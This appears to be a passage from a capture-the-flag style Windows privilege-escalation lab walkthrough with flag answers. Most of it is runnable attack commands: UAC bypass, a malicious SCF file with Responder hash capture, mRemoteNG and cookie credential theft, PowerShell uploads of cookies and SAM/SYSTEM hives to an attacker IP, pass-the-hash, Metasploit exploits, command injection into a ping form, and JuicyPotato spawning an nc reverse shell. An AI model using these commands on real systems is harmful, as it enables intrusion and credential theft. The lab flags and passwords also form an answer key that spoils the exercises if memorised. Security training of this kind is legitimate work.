[img: Figure 76.5 — Lab execution and output verification (Page 76)]
Figure 76.5 — Lab execution and output verification (Page 76)

#### Technical Methodology & Exploit Execution:

```
1
runas /user:jonsnow powershell
```

we will be prompted for the password

And we have the shell of ‘jonsnow’:

But we can not take the flag just yet:

Our access to the Administrator folder (and everything in it) is still denied.
We will have to run the tool ‘Bypass-UAC.ps1’.
On the original terminal – we will copy the tool to ‘C:\Users\public’;

```
1
cp .\Bypass-UAC.ps1 C:\Users\Public
```

[img: Figure 77.1 — Lab execution and output verification (Page 77)]
Figure 77.1 — Lab execution and output verification (Page 77)

[img: Figure 77.2 — Lab execution and output verification (Page 77)]
Figure 77.2 — Lab execution and output verification (Page 77)

[img: Figure 77.3 — Lab execution and output verification (Page 77)]
Figure 77.3 — Lab execution and output verification (Page 77)

[img: Figure 77.4 — Lab execution and output verification (Page 77)]
Figure 77.4 — Lab execution and output verification (Page 77)

[img: Figure 77.5 — Lab execution and output verification (Page 77)]
Figure 77.5 — Lab execution and output verification (Page 77)

Then on ‘jonsnow’ terminal we run the commands:

```
1
2
powershell -ep bypass
Import-Module .\Bypass-UAC.ps1
```

Bypass-UAC -Method UacMethodSysprep

When executed, an administrator terminal shall be opened, let’s cat the flag
and output it to flag.txt file in ‘pmorgan’ Desktop:

[img: Figure 78.1 — Lab execution and output verification (Page 78)]
Figure 78.1 — Lab execution and output verification (Page 78)

[img: Figure 78.2 — Lab execution and output verification (Page 78)]
Figure 78.2 — Lab execution and output verification (Page 78)

[img: Figure 78.3 — Lab execution and output verification (Page 78)]
Figure 78.3 — Lab execution and output verification (Page 78)

[img: Figure 78.4 — Lab execution and output verification (Page 78)]
Figure 78.4 — Lab execution and output verification (Page 78)

### Interacting with Users

Lab Question (Page 79): Using the techniques in this section obtain the cleartext credentials for the SCCM_SVC user.

Flag / Answer: `Password1`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the windows target machine with the
provided credentials.
We will create a malicious SCF (Shell Command File) file, and put it in a writable
path, we will take our user’s documents folder.
First we will create it as txt file (let’s call it test.txt), and put in it the script:
[Shell]
Command=2
IconFile=\`<attacker-IP>`\share\legit.ico
[Taskbar]
Command=ToggleDesktop

Then we change the name of the file to ‘@Malicious’ (the ‘@’ purpose it for
the file to appear at the top of the files list, if it comes to that, in our case the
file is the only file in the folder, but we will keep that for good practice).

Once the malicious SCF File is in place within
‘C:\Users\htb-student\Documents’,

[img: Figure 79.1 — Lab execution and output verification (Page 79)]
Figure 79.1 — Lab execution and output verification (Page 79)

[img: Figure 79.2 — Lab execution and output verification (Page 79)]
Figure 79.2 — Lab execution and output verification (Page 79)

#### Technical Methodology & Exploit Execution:

```
1
sudo responder -w -v -I tun0
```

where ‘tun0’ is the network interface connected to the target machine (which
we can confirm with ‘ifconfig’:

.
.

Now, on the target machine we will re-enter ‘Documents’ folder, that will
trigger the ‘scf’ script, and give the hashes:

*There will be more than one NTLMv2 hash value of ‘sccm_svc’ with different
values, that is because the ‘challenge’ that was imbued with the password’s
hash are different every time. *
We take one of the hashes (doesn’t matter which one) – and we will store the
hash value in a file called ‘hash.txt’ (make sure to remove all spaces and new
lines).
We will use hashcat tool to bruteforce-crack the NTLMv2 hash. first we will
need a wordlist, we will use rockyou wordlist to bruteforce the hash run the
command:

[img: Figure 80.1 — Lab execution and output verification (Page 80)]
Figure 80.1 — Lab execution and output verification (Page 80)

[img: Figure 80.2 — Lab execution and output verification (Page 80)]
Figure 80.2 — Lab execution and output verification (Page 80)

[img: Figure 80.3 — Lab execution and output verification (Page 80)]
Figure 80.3 — Lab execution and output verification (Page 80)

```
1
hashcat -m 5600 hash.txt rockyou.txt
```

(-m 5600 is for NTLMv2 hashes):

[img: Figure 81.1 — Lab execution and output verification (Page 81)]
Figure 81.1 — Lab execution and output verification (Page 81)

### Pillaging

Lab Question (Page 82): Access the target machine using Peter’s credentials and check which applications are installed. What’s the application installed used to manage and connect to remote systems?

Flag / Answer: `mRemoteNG`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the Windows target machine with the
provided credentials.
Then, we will open powershell and run the sequence of commands:
$INSTALLED = Get-ItemProperty
HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall*
|  Select-Object DisplayName, DisplayVersion,
InstallLocation

$INSTALLED += Get-ItemProperty
HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion

Uninstall* | Select-Object DisplayName, DisplayVersion,
InstallLocation

$INSTALLED | ?{ $_.DisplayName -ne $null } | sort-object -
Property DisplayName -Unique | Format-Table -AutoSize
To enumerate the list of applications from the registry, and display the results,
one result immediately catches the eye (marked red arrow):

The ‘mRemoteNG’ -  mRemoteNG is a fork of mRemote: an open source,
tabbed, multi-protocol, remote connections manager for Windows.
mRemoteNG adds bug fixes and new features to mRemote and allows you to
view all of your remote connections in a simple yet powerful tabbed interface.

[img: Figure 82.1 — Lab execution and output verification (Page 82)]
Figure 82.1 — Lab execution and output verification (Page 82)

Lab Question (Page 83): Find the configuration file for the application you identify and attempt to obtain the credentials for the user Grace. What is the password for the local account, Grace?

Flag / Answer: `Princess01!`

#### Technical Methodology & Exploit Execution:

first we will need to find the configuration file, we can use the same
approach we did with ‘bob_adm’ earlier in this module, this time with grace,
and for the path ‘“C:\Users\peter\AppData\Roaming\mRemoteNG”’ (the path
of our ‘mRemoteNG’ application found at the a last question):

```
1
Get-ChildItem -Path "C:\Users\peter\AppData\Roaming\mRemoteNG" -Recurse -ErrorAction SilentlyContinue -Force | Select-String -Pattern "grace" -ErrorAction SilentlyContinue | ForEach-Object { $_; ""; }
```

Or we can go directly to the configuration file of the application ‘confCons.xml’,
which we see on the result screenshot above.

Anyway there will several results, some of which will have the encrypted
password (along with the ingredients to decrypt it).
It doesn’t matters which result we take, as long it belongs to ‘grace’.
We will use the decryption tool mRemoteNG-Decrypt, we will download it to
the pwnbox attacking maching, unzip it, and get the python script in it.
On terminal, we run the command:

```
1
2
3
python3 mremoteng_decrypt.py -s
"s1LN9UqWy2QFv2aKvGF42YRfFvp0bytu04yyCuVQiI12MQvkYT3XcOxWaLT
z0aSNjRjr3Rilf6Xb4XQ="
```

[img: Figure 83.1 — Lab execution and output verification (Page 83)]
Figure 83.1 — Lab execution and output verification (Page 83)

Lab Question (Page 84): Log in as Grace and find the cookies for the slacktestapp.com website. Use the cookie to log in into slacktestapp.com from a browser within the RDP session and submit the flag.

Flag / Answer: `HTB{Stealing_Cookies_To_AccessWebSites}`

#### Technical Methodology & Exploit Execution:

let’s RDP login to Grace user with the obtained credentials from the
previous question ‘Grace: Princess01!’.
Now, cookies are stored within the device – for firefox browser, we will use the
command:

```
1
copy $env:APPDATA\Mozilla\Firefox\Profiles\*.default-release\cookies.sqlite .
```

to copy the cookies from where their store in Firefox data storage files, to the
current directory (‘.’, in the upcoming screenshot it will be Gracse’s Documents
folder, then we run ‘ls’ to confirm successful copy:

Now, we need to get the output file from the target windows machine to the
pwnbox for analysis, directly copy the file’s content to clipboard and paste it in
nano editor of the pwnbox target file will not work.
We will need to transfer the file itself from the target windows machine to the
attacking pwnbox machine.
For the server, we will download to the pwnbox this crude python http server
that I made (‘python -m http.server 8080’ is made to deal with downloads, not
uploads).

[img: Figure 84.1 — Lab execution and output verification (Page 84)]
Figure 84.1 — Lab execution and output verification (Page 84)

[img: Figure 84.2 — Lab execution and output verification (Page 84)]
Figure 84.2 — Lab execution and output verification (Page 84)

Get that python server script to the pwnbox machine, and we will call it
‘server.py’ – let’s run it:

```
1
python3 server.py
```

the server will listen on port 8080:

(ignore the deprecation warning)

on powershell, to upload the file we run the sequence of commands:
$filePath = “.\cookies.sqlite”
$targetUrl = “http://10.10.15.241:8080/upload”

# Create a WebClient object
$webClient = New-Object System.Net.WebClient
$webClient.Headers.Add(“filename”,
[System.IO.Path]::GetFileName($filePath))

# Upload the file
$webClient.UploadFile($targetUrl, $filePath)

Write-Output “File uploaded successfully”
*The pwnbox attacker machine IP is already built in to the script, change it if
required. *:

There will be some numbers displayed (probably the amount of uploaded
bytes), when the upload is finished..

[img: Figure 85.1 — Lab execution and output verification (Page 85)]
Figure 85.1 — Lab execution and output verification (Page 85)

[img: Figure 85.2 — Lab execution and output verification (Page 85)]
Figure 85.2 — Lab execution and output verification (Page 85)

[img: Figure 85.3 — Lab execution and output verification (Page 85)]
Figure 85.3 — Lab execution and output verification (Page 85)

#### Technical Methodology & Exploit Execution:

```
1
python3 cookieextractor.py --dbpath "cookies.sqlite" --host
```

slack –cookie d

The cookie is the long string (element at index 3, counting from 0 – the long
string of ‘xoxd-……==’).

Now that have the cookie value, let’s open Firefox at the target machine, and go
to slacktestapp.com:

[img: Figure 86.1 — Lab execution and output verification (Page 86)]
Figure 86.1 — Lab execution and output verification (Page 86)

[img: Figure 86.2 — Lab execution and output verification (Page 86)]
Figure 86.2 — Lab execution and output verification (Page 86)

[img: Figure 86.3 — Lab execution and output verification (Page 86)]
Figure 86.3 — Lab execution and output verification (Page 86)

[img: Figure 86.4 — Lab execution and output verification (Page 86)]
Figure 86.4 — Lab execution and output verification (Page 86)

We are not logged in, on the top-right side of the browser there is a cookie
icon, click it, open the cookie name of ‘d’, and enter the cookie we got to the
‘Value’ field, save:

and refresh:

[img: Figure 87.1 — Lab execution and output verification (Page 87)]
Figure 87.1 — Lab execution and output verification (Page 87)

[img: Figure 87.2 — Lab execution and output verification (Page 87)]
Figure 87.2 — Lab execution and output verification (Page 87)

Lab Question (Page 88): Log in as Jeff via RDP and find the password for the restic backups. Submit the password as the answer.

Flag / Answer: `Superbackup!`

#### Technical Methodology & Exploit Execution:

proceeding from where we left off:

We can obtain Jeff’s credentials ‘Jeff:Webmaster001!’
Let’s RDP to his user:

Right on Desktop.. this file looks interesting:

We have the password!

[img: Figure 88.1 — Lab execution and output verification (Page 88)]
Figure 88.1 — Lab execution and output verification (Page 88)

[img: Figure 88.2 — Lab execution and output verification (Page 88)]
Figure 88.2 — Lab execution and output verification (Page 88)

[img: Figure 88.3 — Lab execution and output verification (Page 88)]
Figure 88.3 — Lab execution and output verification (Page 88)

Lab Question (Page 89): Restore the directory containing the files needed to obtain the password hashes for local users. Submit the Administrator hash as the answer.

Flag / Answer: `bac9dc5b7b4bec1d83e0e9c04b477f26`

#### Technical Methodology & Exploit Execution:

continuing from where we left off, we have the password for ‘restic’
backup services in ‘E:\restic’, let’s put it as environment variable with the

```
1
2
powershell command:
$env:RESTIC_PASSWORD = 'Superbackup!'
```

With this, every ‘restic’ operation we make on ‘E:\restic’ shall be accepted
without password prompt.

Now that we have that, let’s list the repositories we have on the target
machine, we will use the command:
restic.exe -r E:\restic\ snapshots

5 snapshots, 3 of them belong to the path ‘C:\Windows\System32\config’ –
where important security files are located.
The last of which, is more updated than the others. Its ID is ‘b2f5caa0’ – let’s
download it:
restic.exe -r E:\restic\ restore b2f5caa0 –target
C:\Restore

The repository was successfully restored, and it was uploaded up backup by the
Administrator which looks promising.

[img: Figure 89.1 — Lab execution and output verification (Page 89)]
Figure 89.1 — Lab execution and output verification (Page 89)

[img: Figure 89.2 — Lab execution and output verification (Page 89)]
Figure 89.2 — Lab execution and output verification (Page 89)

[img: Figure 89.3 — Lab execution and output verification (Page 89)]
Figure 89.3 — Lab execution and output verification (Page 89)

On ‘C:' – we now have ‘Restore’ folder:

Let’s go in there, into ‘C:\Restore\C\Windows\System32\config’ – a snapshot of
‘C:\Windows\System32\config’, and among other we will see those files:

SAM, SECURITY , SYSTEM:
SAM:

SECURITY:

[img: Figure 90.1 — Lab execution and output verification (Page 90)]
Figure 90.1 — Lab execution and output verification (Page 90)

[img: Figure 90.2 — Lab execution and output verification (Page 90)]
Figure 90.2 — Lab execution and output verification (Page 90)

[img: Figure 90.3 — Lab execution and output verification (Page 90)]
Figure 90.3 — Lab execution and output verification (Page 90)

[img: Figure 90.4 — Lab execution and output verification (Page 90)]
Figure 90.4 — Lab execution and output verification (Page 90)

SYSTEM:

The SAM contains the encrypted hashes (along with other users data).
The SECURITY contains security audit and policies.
The SYSTEM contains the Boot Key (SYSKEY), which is used to encrypt and
decrypt various elements in the Windows Registry, including the password
hashes in the SAM file.

Together, they can be used to obtain the hashes. Let’s upload them from the
target machine to the attacker pwnbox.
We will use the same crude python server in the pwnbox and the same PowerShell upload script on the target machine we used to upload Graces’s cookies from the target machine to the attacking pwnbox machine:

```
1
2
3
4
5
6
$filePath = ".\`<target-File>`"
$targetUrl = "http://10.10.15.241:8080/upload"

# Create a WebClient object
$webClient = New-Object System.Net.WebClient
$webClient.Headers.Add("filename", [System.IO.Path]::GetFileName($filePath))
```

# Upload the file
$webClient.UploadFile($targetUrl, $filePath)

Write-Output “File uploaded successfully”

[img: Figure 91.1 — Lab execution and output verification (Page 91)]
Figure 91.1 — Lab execution and output verification (Page 91)

[img: Figure 91.2 — Lab execution and output verification (Page 91)]
Figure 91.2 — Lab execution and output verification (Page 91)

#### Technical Methodology & Exploit Execution:

```
1
secretsdump.py -system SYSTEM -security SECURITY -sam SAM
```

local
and here are our hashes:

[img: Figure 92.1 — Lab execution and output verification (Page 92)]
Figure 92.1 — Lab execution and output verification (Page 92)

[img: Figure 92.2 — Lab execution and output verification (Page 92)]
Figure 92.2 — Lab execution and output verification (Page 92)

Lab Question (Page 93): Optional. Use the hash with a Pass-The-Hash technique to log in as the Administrator. Mark DONE when complete.

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

we will use pash the hash with the tool ‘evil-winrm’ targeting the
‘WinRM’ (windows remote management) service (port 5985):

```
1
2
evil-winrm -i <target-IP> -u administrator -H
bac9dc5b7b4bec1d83e0e9c04b477f26
```

we will login and enter ‘whoami’ to establish proof of concept.

[img: Figure 93.1 — Lab execution and output verification (Page 93)]
Figure 93.1 — Lab execution and output verification (Page 93)

[img: Figure 93.2 — Lab execution and output verification (Page 93)]
Figure 93.2 — Lab execution and output verification (Page 93)

### Miscellaneous Techniques

Lab Question (Page 94): Using the techniques in this section, find the cleartext password for an account on the target host.

Flag / Answer: `!QAZXSW@3edc`

#### Technical Methodology & Exploit Execution:

First, we will RDP login to the target machine with the provided
credentials.
Then -we open powershell and run the command:

```
1
Get-LocalUser
```

Very quickly we can observe the cleartext password of the user ‘secsvc’

[img: Figure 94.1 — Lab execution and output verification (Page 94)]
Figure 94.1 — Lab execution and output verification (Page 94)

### Windows Server

Lab Question (Page 95): Obtain a shell on the target host, enumerate the system and escalate privileges. Submit the contents of the flag.txt file on the Administrator Desktop.

Flag / Answer: `L3gacy_st1ill_pr3valent!`

#### Technical Methodology & Exploit Execution:

we will first try to connect with the usual RDP command:

It will not work, the windows server 2008 machine does not fits to handly the
newer TLS versions required for the RDP connection, we will have to perform a
slight modification to the RDP connection command:

```
1
xfreerdp /v:<Target IP> /u:<username> /p:<password> /sec:rdp /dynamic-resolution
```

the ‘/sec:rdp’ means we run the connection with more basic RDP connection
rather than more advanced TLS – while being less secure, it is more compatible
to older windows (like windows server 2008:

[img: Figure 95.1 — Lab execution and output verification (Page 95)]
Figure 95.1 — Lab execution and output verification (Page 95)

[img: Figure 95.2 — Lab execution and output verification (Page 95)]
Figure 95.2 — Lab execution and output verification (Page 95)

[img: Figure 95.3 — Lab execution and output verification (Page 95)]
Figure 95.3 — Lab execution and output verification (Page 95)

And we are connected – windows server 2008:

This machine also has ‘C:\Tools’ – let’s open it up:

We can observe the tool ‘Sherlock’ – a powershell script, used for enumeration
of missing patches for application and services, used for older versions such as
Windows server 2008:
‘For an older OS like Windows Server 2008, we can use an enumeration script
like Sherlock to look for missing patches. We can also use something like Windows-Exploit-
Suggester, which takes the results of the systeminfo command as an input, and compares the
patch level of the host against the Microsoft vulnerability database to detect potential missing
patches on the target. If an exploit exists in the Metasploit framework for the given missing
patch, the tool will suggest it.’
Ok now that we know what it is – let’s use it. Open powershell, cd the ways to
‘C:\Tools’

```
1
cd C:\Tools
```

[img: Figure 96.1 — Lab execution and output verification (Page 96)]
Figure 96.1 — Lab execution and output verification (Page 96)

[img: Figure 96.2 — Lab execution and output verification (Page 96)]
Figure 96.2 — Lab execution and output verification (Page 96)

#### Technical Methodology & Exploit Execution:

```
1
Set-ExecutionPolicy bypass -Scope process
```

We will be prompted for confirmation, enter ‘Y’ for accept:

Now we can run the ‘Sherlock’ script – we will use the sequence of commands:

```
1
2
Import-Module .\Sherlock.ps1
Find-AllVulns
```

[img: Figure 97.1 — Lab execution and output verification (Page 97)]
Figure 97.1 — Lab execution and output verification (Page 97)

[img: Figure 97.2 — Lab execution and output verification (Page 97)]
Figure 97.2 — Lab execution and output verification (Page 97)

[img: Figure 97.3 — Lab execution and output verification (Page 97)]
Figure 97.3 — Lab execution and output verification (Page 97)

There are several possible vulnerabilities, which their ‘VulnStatus’ is stated as
‘Appear Vulnerable’.
In this write up we will go with the same vulnerability used by the section – the
second option appeared on the results – ‘Task Scheduler .XML’, which has this
MS10_092 Windows Task Scheduler ‘.XML’ Privilege Escalation exploit for the
CVE-2010-3338 and CVE-2010-3888
Now this is how we will proceed – we will first use Metasploit ‘Meterpreters’s
‘smb delivery’ module  to initiate a reverse shell of the current user (‘htb-
student’), that shell will run on 32bit process, we will migrate the shell to a
64bit process (basically allocating some of its resources for our shell purpose
‘leeching’ you may call it), then on the 64bit process we will use it to run our

```
1
exploit, open SYSTEM privileges second reverse shell.
```

Ok let’s start with the first – ordinary (normal privileged) reverse shell – let’s
open Metasploit with ‘sudo msfconsole’ (important, use sudo! As we will deal
with privileged ports) on our attacking pwnbox, and enter the following
settings:

```
1
2
3
4
use exploit/windows/smb/smb_delivery
set target DLL
set SRVHOST <attacker-IP>
set LHOST <attacker-IP>
```

We can also enter ‘show options’ to confirm everything is in order.
When ready, we enter:

```
1
exploit
```

[img: Figure 98.1 — Lab execution and output verification (Page 98)]
Figure 98.1 — Lab execution and output verification (Page 98)

#### Technical Methodology & Exploit Execution:

sessions -i 1
and then we will have a powershell terminal (i think this is powershell, so the
background-color of the commands will be sea-blue):
getuid
to get the current user:

[img: Figure 99.1 — Lab execution and output verification (Page 99)]
Figure 99.1 — Lab execution and output verification (Page 99)

[img: Figure 99.2 — Lab execution and output verification (Page 99)]
Figure 99.2 — Lab execution and output verification (Page 99)

[img: Figure 99.3 — Lab execution and output verification (Page 99)]
Figure 99.3 — Lab execution and output verification (Page 99)

[img: Figure 99.4 — Lab execution and output verification (Page 99)]
Figure 99.4 — Lab execution and output verification (Page 99)

We are htb-student. We need to proceed to escalate our privileges, as planned
above.
We will do it by ‘migrating’ our shell from the current process it is running on –
to a 64bit process (which is required – else the exploit won’t work).
First let’s see our current process ID:
getpid

Its 2248.

Now let’s see our running process:

```
1
ps
```

*
*

[img: Figure 100.1 — Lab execution and output verification (Page 100)]
Figure 100.1 — Lab execution and output verification (Page 100)

[img: Figure 100.2 — Lab execution and output verification (Page 100)]
Figure 100.2 — Lab execution and output verification (Page 100)

[img: Figure 100.3 — Lab execution and output verification (Page 100)]
Figure 100.3 — Lab execution and output verification (Page 100)

We will look on the processes whose Arch says x64 – in theory every process
which runs on 64bits should be suffice, but there are variable and success does
not guaranteed, either way we will go on ‘conhost.exe’ – PID 2776.
We will run
migrate 2776
to performs the process migration:

Now our shell is running on 64bit process, we can proceed from the exploit.
Now let’s run ‘background’ to return to the Metasploit CLI (without closing our
session, that will be in the background):

And then on the CLI we run the following settings:

```
1
2
3
4
use windows/local/ms10_092_schelevator
set SESSION 1
set LHOST <attacker-IP>
set LPORT 4445
```

And when ready, we run

```
1
exploit
```

[img: Figure 101.1 — Lab execution and output verification (Page 101)]
Figure 101.1 — Lab execution and output verification (Page 101)

[img: Figure 101.2 — Lab execution and output verification (Page 101)]
Figure 101.2 — Lab execution and output verification (Page 101)

#### Technical Methodology & Exploit Execution:

```
1
type C:\Users\Administrator\Desktop\flag.txt
```

*Note – there are probably more exploits out there found on ‘Sherlock’ tools
that are exploitable, but for this writeup one method is enough. *

[img: Figure 102.1 — Lab execution and output verification (Page 102)]
Figure 102.1 — Lab execution and output verification (Page 102)

[img: Figure 102.2 — Lab execution and output verification (Page 102)]
Figure 102.2 — Lab execution and output verification (Page 102)

[img: Figure 102.3 — Lab execution and output verification (Page 102)]
Figure 102.3 — Lab execution and output verification (Page 102)

[img: Figure 102.4 — Lab execution and output verification (Page 102)]
Figure 102.4 — Lab execution and output verification (Page 102)

### Windows Desktop Versions

Lab Question (Page 103): Enumerate the target host and escalate privileges to SYSTEM. Submit the contents of the flag on the Administrator Desktop.

Flag / Answer: `Cm0n_l3ts_upgRade_t0_win10!`

#### Technical Methodology & Exploit Execution:

First, we will RDP connect to the target machine (the usual command)
with the provided credentials:
Searching ‘system’ on search bar and open the system details:

We can very quickly observe that the target machine is Windows 7.
Also the cmd command
systeminfo
will do the job:

Well this machine also has ‘C:\Tools’:

And it has the same ‘Sherlock’ enumeration script for vulnerabilities, let’s use it.
We run on powershell on the path the same sequence of commands we did on
the previous section to run sherlock:

[img: Figure 103.1 — Lab execution and output verification (Page 103)]
Figure 103.1 — Lab execution and output verification (Page 103)

[img: Figure 103.2 — Lab execution and output verification (Page 103)]
Figure 103.2 — Lab execution and output verification (Page 103)

[img: Figure 103.3 — Lab execution and output verification (Page 103)]
Figure 103.3 — Lab execution and output verification (Page 103)

```
1
Set-ExecutionPolicy bypass -Scope process
```

```
1
2
Import-Module .\Sherlock.ps1
Find-AllVulns
```

*
*

[img: Figure 104.1 — Lab execution and output verification (Page 104)]
Figure 104.1 — Lab execution and output verification (Page 104)

[img: Figure 104.2 — Lab execution and output verification (Page 104)]
Figure 104.2 — Lab execution and output verification (Page 104)

#### Technical Methodology & Exploit Execution:

```
1
type C:\Users\Administrator\Desktop\flag.txt
```

*we can also redirect the output to a file with the command

```
1
type C:\Users\Administrator\Desktop\flag.txt > flag.txt
```

for easier coping the flag’s content*

[img: Figure 105.1 — Lab execution and output verification (Page 105)]
Figure 105.1 — Lab execution and output verification (Page 105)

[img: Figure 105.2 — Lab execution and output verification (Page 105)]
Figure 105.2 — Lab execution and output verification (Page 105)

[img: Figure 105.3 — Lab execution and output verification (Page 105)]
Figure 105.3 — Lab execution and output verification (Page 105)

### Capstone: Skills Assessment

Lab Question (Page 106): Which two KBs are installed on the target system? (Answer format: 3210000&3210060)

Flag / Answer: `3199986&3200970`

#### Technical Methodology & Exploit Execution:

the first thing we will notice that there no provided credentials to the
target machine, it means no RDP login as initial step.
Let’s nmap the target machine – we will use the command:

```
1
nmap 10.129.225.46 -sV -p- -Pn
```

*-sV – enhanced service inspection, -Pn – assume the host is up and running
and -p- means to scan all ports. *

Ok so our target is, as expected – a windows machine. we have RDP service on,
and http as well.
As the RDP requires credentials, let’s try inspecting the http:
Let’s open the browser and enter ‘http://`<target-IP>`/’:

[img: Figure 106.1 — Lab execution and output verification (Page 106)]
Figure 106.1 — Lab execution and output verification (Page 106)

[img: Figure 106.2 — Lab execution and output verification (Page 106)]
Figure 106.2 — Lab execution and output verification (Page 106)

We get to this connection tester, where we are expected to enter IP
Let’s test it with a simple localhost ‘127.0.0.1’:

That’s fine enough, 2 packets were sent, 2 received, 100% success rate.

Let’s add the flag ‘-n 1’ to send a single packet:

Success, 1 packet was sent.

It seems that the mechanism behinds the website takes out input and
concatenate it to the word ping so our user input of ‘127.0.0.1 -n 1’ the server
does the concatenation of ‘ping’ + ‘127.0.0.1 -n 1’ →  ‘ping 127.0.0.1 -n 1’ and
runs the command in its systems.

We can easily abuse such a mechanism with a command injection – let’s try this
input to check the theory ‘127.0.0.1 -n 1 && whoami’ – the input will ping the
localhost once, then run ‘whoami’ and give us the user who runs the
commands within the target machine:

Success, it seems our user is ‘defaultappool’.

Now that we had confirmed that we can run command injection, the next
command that we will run is:
127.0.0.1 -n 1 && wmic qfe list brief /format:table

[img: Figure 107.1 — Lab execution and output verification (Page 107)]
Figure 107.1 — Lab execution and output verification (Page 107)

[img: Figure 107.2 — Lab execution and output verification (Page 107)]
Figure 107.2 — Lab execution and output verification (Page 107)

[img: Figure 107.3 — Lab execution and output verification (Page 107)]
Figure 107.3 — Lab execution and output verification (Page 107)

[img: Figure 108.1 — Lab execution and output verification (Page 108)]
Figure 108.1 — Lab execution and output verification (Page 108)

[img: Figure 108.2 — Lab execution and output verification (Page 108)]
Figure 108.2 — Lab execution and output verification (Page 108)

[img: Figure 108.3 — Lab execution and output verification (Page 108)]
Figure 108.3 — Lab execution and output verification (Page 108)

Now, those hotfixes are referred by Microsoft as ‘Knowledge Base’ – or KB. And
in our command we request the WMI for ‘update codes’ – about installed
updates (hotfixes) for Windows.
Now that we analyzed the command – let’s run it and present the output:

We can see the answer we seek is ‘3199986&3200970’.
Here is more beautified format of the output:

We can observe that the output shows two installed updates on the system,
identified by their KB numbers (KB3199986 and KB3200970). Both were
installed by the system account (NT AUTHORITY\SYSTEM) on 11/21/2016. The
description field indicates the nature of the updates, with one being a general
update and the other a security update. Other fields like FixComments,
InstallDate, Name, ServicePackInEffect, and Status are either empty or not
provided in this output.

[img: Figure 109.1 — Lab execution and output verification (Page 109)]
Figure 109.1 — Lab execution and output verification (Page 109)

[img: Figure 109.2 — Lab execution and output verification (Page 109)]
Figure 109.2 — Lab execution and output verification (Page 109)

[img: Figure 109.3 — Lab execution and output verification (Page 109)]
Figure 109.3 — Lab execution and output verification (Page 109)

Lab Question (Page 110): Find the password for the ldapadmin account somewhere on the system.

Flag / Answer: `car3ful_st0rinG_cr3d$`

#### Technical Methodology & Exploit Execution:

important – do the third question first to obtain system privileges,
as they will be required for the completion of this question.
From this point we assume that the third question was completed and we
proceed from where we were left from the third question
Continuing From the SYSTEM shell obtained in the third question, we will need
PowerShell, if you initiated PowerShell reverse shell in the first place, very well.
If you initiated a cmd reverse shell, please enter:

```
1
powershell
```

to upgrade the shell from cmd to powershell:

We will need the ‘Get-ChildItem’ searcher (that’s why powershell is required,
cmd does not supports that function), we will look for ‘ldapadmin’ within
‘C:\Users’ (the original user we obtained - ‘defaultappool’ (the service account)
does not has the necessary permissions to inspect that path as it is contains
data of other users, running the search with ‘defaultappool’ will find nothing,
that’s why we need the SYSTEM account, and from that doing the third
question before the second question), either way this is the search command:

[img: Figure 110.1 — Lab execution and output verification (Page 110)]
Figure 110.1 — Lab execution and output verification (Page 110)

Lab Question (Page 111): Escalate privileges and submit the contents of the flag.txt file on the Administrator Desktop.

Flag / Answer: `Ev3ry_sysadm1ns_n1ghtMare!`

#### Technical Methodology & Exploit Execution:

Continuing from this ‘Connection Tester’ we obtained at the end of
the first question, we will attempt to first gain normal reverse shell:
let’s see if we can use this ‘Connection Tester’ to run a powershell command,
let’s try:
127.0.0.1 -n 1 && powershell pwd

Ok we have our path ‘C:\windows\system32\inetsrv’ – we can run powershell
scripts.
Let’s initiate a reverse shell – we will go revshell and generate windows

```
1
powershell #3 base64 payload – targeting our attacker pwnbox machine IP , and
```

port 4444:

[img: Figure 111.1 — Lab execution and output verification (Page 111)]
Figure 111.1 — Lab execution and output verification (Page 111)

[img: Figure 111.2 — Lab execution and output verification (Page 111)]
Figure 111.2 — Lab execution and output verification (Page 111)

Let’s initiate reverse shell listener:

```
1
nc -lnvp 4444
```

And enter our reverse shell payload to the ‘Connection Tester’:
127.0.0.1 -n 1 && powershell -e <base64 payload>
In the website there will be no visible output:

But we will get a shell (powershell), let’s check our user again:

Ok it is the ordinary user, time to elevate the privileges.

[img: Figure 112.1 — Lab execution and output verification (Page 112)]
Figure 112.1 — Lab execution and output verification (Page 112)

[img: Figure 112.2 — Lab execution and output verification (Page 112)]
Figure 112.2 — Lab execution and output verification (Page 112)

[img: Figure 112.3 — Lab execution and output verification (Page 112)]
Figure 112.3 — Lab execution and output verification (Page 112)

[img: Figure 112.4 — Lab execution and output verification (Page 112)]
Figure 112.4 — Lab execution and output verification (Page 112)

[img: Figure 112.5 — Lab execution and output verification (Page 112)]
Figure 112.5 — Lab execution and output verification (Page 112)

Let’s run:

```
1
whoami /priv
```

to check our privileges:

We have ‘SeImpersonatePrivilege’, and its enabled. We encountered that
before in ‘SeImpersonate and SeAssignPrimaryToken’ section.
Last time we used ‘PrintSpoofer’ to elevate the privileges to SYSTEM, it will not
work this time (and soon we will see why), we will use instead another tool
mentioned in the section – ‘JuicyPotato’, we will also need ‘nc64.exe’ (same as
the nc.exe used in the last time), this time it is not provided for us in the target
machine, we will have to bring it with us from the attacking pwnbox.

Before we download the bring the tools to the target machine let’s make a
‘C:\Tools’ in the target machine, and cd our way there:

```
1
mkdir C:\Tools
```

```
1
cd C:\Tools
```

[img: Figure 113.1 — Lab execution and output verification (Page 113)]
Figure 113.1 — Lab execution and output verification (Page 113)

[img: Figure 113.2 — Lab execution and output verification (Page 113)]
Figure 113.2 — Lab execution and output verification (Page 113)

#### Technical Methodology & Exploit Execution:

c:\Tools\JuicyPotato.exe -l 53375 -p
c:\windows\system32\cmd.exe -a “/c c:\Tools\nc.exe
10.10.15.241 4445 -e cmd.exe” -t * -c “{7A6D9C0A-1E7A-41B6-
82B4-C3F7A27BA381}”

[img: Figure 114.1 — Lab execution and output verification (Page 114)]
Figure 114.1 — Lab execution and output verification (Page 114)

[img: Figure 114.2 — Lab execution and output verification (Page 114)]
Figure 114.2 — Lab execution and output verification (Page 114)

#### Technical Methodology & Exploit Execution:

```
1
type C:\Users\Administrator\Desktop\flag.txt
```

Alternatively, we can initiate SYSTEM POWERSHELL reverse shell with the
command:
c:\Tools\JuicyPotato.exe -l 53375 -p
c:\windows\system32\WindowsPowerShell\v1.0\powershell.exe -a
“-c c:\Tools\nc.exe 10.10.15.241 4445 -e powershell.exe” -t

- -c “{7A6D9C0A-1E7A-41B6-82B4-C3F7A27BA381}”

[img: Figure 115.1 — Lab execution and output verification (Page 115)]
Figure 115.1 — Lab execution and output verification (Page 115)

